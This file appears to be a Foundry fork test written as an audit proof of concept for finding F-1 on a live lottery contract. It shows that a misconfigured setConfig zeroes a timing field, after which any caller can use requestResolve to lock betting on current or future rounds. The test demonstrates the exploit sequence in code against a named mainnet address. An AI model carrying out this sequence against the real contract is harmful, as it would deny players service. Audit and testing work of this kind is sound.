// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test, console2} from "forge-std/Test.sol";

/// @notice Fork test for finding F-1 in slvr-analysis.md.
///
/// Claim being tested: on the current SLVR lottery, `setConfig` treats `type(uint64).max` as "leave
/// earliestRequestTimeBeforeEnd unchanged", so an owner who re-applies some OTHER setting with a
/// default (all-zero) Config struct silently sets it to 0. With it at 0, `requestResolve` skips its
/// timing check, and anyone can lock betting for the current round, or for any future round.
///
/// Everything runs on a LOCAL copy (fork) of the chain. The owner is impersonated with a cheatcode,
/// so no key is needed and nothing is ever sent to the real network.

/// Only the parts of the live contract this test touches. Matching the function signatures is all
/// that is needed to call it, so we do not need the project's source code.
interface ILottery {
    struct Config {
        uint16 protocolFeeBps;
        uint16 jackpotFeeBps;
        uint16 stakerFeeBps;
        address revenueRecipient;
        address stakingContract;
        address teamWallet;
        address voteEscrow;
        address randomnessProvider;
        uint256 slvrPerRound;
        uint64 earliestRequestTimeBeforeEnd;
    }

    error TooEarlyToRequest();
    error ResolveRequested();

    function owner() external view returns (address);
    function setConfig(Config calldata c) external;
    function earliestRequestTimeBeforeEnd() external view returns (uint64);
    function protocolFeeBps() external view returns (uint16);
    function currentRoundId() external view returns (uint256);
    function roundStart(uint256 roundId) external view returns (uint256);
    function roundOpen(uint256 roundId) external view returns (bool);
    function minBetPerSquare() external view returns (uint256);
    function requestResolve(uint256 roundId) external;
    function bet(uint256 roundId, uint8[] calldata squares, uint256[] calldata amounts) external payable;
}

contract F1_BettingLockout is Test {
    uint256 constant ACCOUNT_DEPOSIT = 0.0001 ether; // one-time fee for a first-time bettor

    ILottery lottery;
    address owner;
    address attacker = makeAddr("attacker");
    address playerA = makeAddr("playerA");
    address playerB = makeAddr("playerB");

    function setUp() public {
        // Fork the live chain at its latest block. RPC must be set in your shell.
        vm.createSelectFork(vm.envString("RPC"));
        // parseAddress avoids Solidity's address-checksum check on a typed-in literal.
        lottery = ILottery(vm.parseAddress("0xa1e5213505772B195FD7AE3b4a6b27B58Cf72A3D"));
        owner = lottery.owner();
    }

    // ---------------------------------------------------------------- helpers

    /// The owner "re-applies the current protocol fee" through setConfig. That is a no-op for the fee,
    /// but the struct's last field is left at its default 0 instead of type(uint64).max.
    function _ownerForgetsTheSentinel() internal {
        ILottery.Config memory cfg; // every field starts at zero or the zero address
        cfg.protocolFeeBps = lottery.protocolFeeBps();
        // cfg.earliestRequestTimeBeforeEnd stays 0, where "skip" would have been type(uint64).max
        vm.prank(owner);
        lottery.setConfig(cfg);
    }

    function _oneSquareBet() internal view returns (uint8[] memory squares, uint256[] memory amounts, uint256 value) {
        squares = new uint8[](1);
        squares[0] = 0;
        amounts = new uint256[](1);
        amounts[0] = lottery.minBetPerSquare();
        value = amounts[0] + ACCOUNT_DEPOSIT;
    }

    // ------------------------------------------------------------------ tests

    /// Lock out the CURRENT round, and show that a normal bet still works before the attack.
    function test_F1_zeroTimingValueLetsAnyoneLockOutBetting() public {
        // 1. Move the local clock to the first second of the next round (a fresh round, betting open).
        uint256 round = lottery.currentRoundId() + 1;
        vm.warp(lottery.roundStart(round) + 1);
        assertEq(lottery.currentRoundId(), round);
        assertTrue(lottery.roundOpen(round));

        // 2. Today's world: the value is 2, so requesting this early is refused.
        assertEq(lottery.earliestRequestTimeBeforeEnd(), 2, "live value should be the default, 2");
        vm.prank(attacker);
        vm.expectRevert(ILottery.TooEarlyToRequest.selector);
        lottery.requestResolve(round);

        // 3. A normal player can bet.
        (uint8[] memory squares, uint256[] memory amounts, uint256 value) = _oneSquareBet();
        vm.deal(playerA, 1 ether);
        vm.prank(playerA);
        lottery.bet{value: value}(round, squares, amounts);

        // 4. The owner makes the mistake.
        _ownerForgetsTheSentinel();
        assertEq(lottery.earliestRequestTimeBeforeEnd(), 0, "setConfig should have zeroed the timing value");

        // 5. Anyone can now request resolution at second 1 of the round. Measure what it costs.
        vm.prank(attacker);
        uint256 gasBefore = gasleft();
        lottery.requestResolve(round);
        console2.log("gas used by the attacker's requestResolve:", gasBefore - gasleft());

        // 6. The round is still inside its betting window, but a new bet is rejected.
        assertTrue(lottery.roundOpen(round), "round is still open");
        vm.deal(playerB, 1 ether);
        vm.prank(playerB);
        vm.expectRevert(ILottery.ResolveRequested.selector);
        lottery.bet{value: value}(round, squares, amounts);
    }

    /// Lock out a round that has not started yet, so betting is already shut when it arrives.
    function test_F1_futureRoundsCanBePreRequested() public {
        uint256 target = lottery.currentRoundId() + 5;

        // Control: with the live value of 2, a future round cannot be requested early.
        vm.prank(attacker);
        vm.expectRevert(ILottery.TooEarlyToRequest.selector);
        lottery.requestResolve(target);

        _ownerForgetsTheSentinel();
        assertEq(lottery.earliestRequestTimeBeforeEnd(), 0);

        // The attacker requests a round that is five rounds away.
        vm.prank(attacker);
        lottery.requestResolve(target);

        // When that round arrives, betting is already shut.
        vm.warp(lottery.roundStart(target) + 1);
        assertEq(lottery.currentRoundId(), target);
        assertTrue(lottery.roundOpen(target));

        (uint8[] memory squares, uint256[] memory amounts, uint256 value) = _oneSquareBet();
        vm.deal(playerB, 1 ether);
        vm.prank(playerB);
        vm.expectRevert(ILottery.ResolveRequested.selector);
        lottery.bet{value: value}(target, squares, amounts);
    }
}
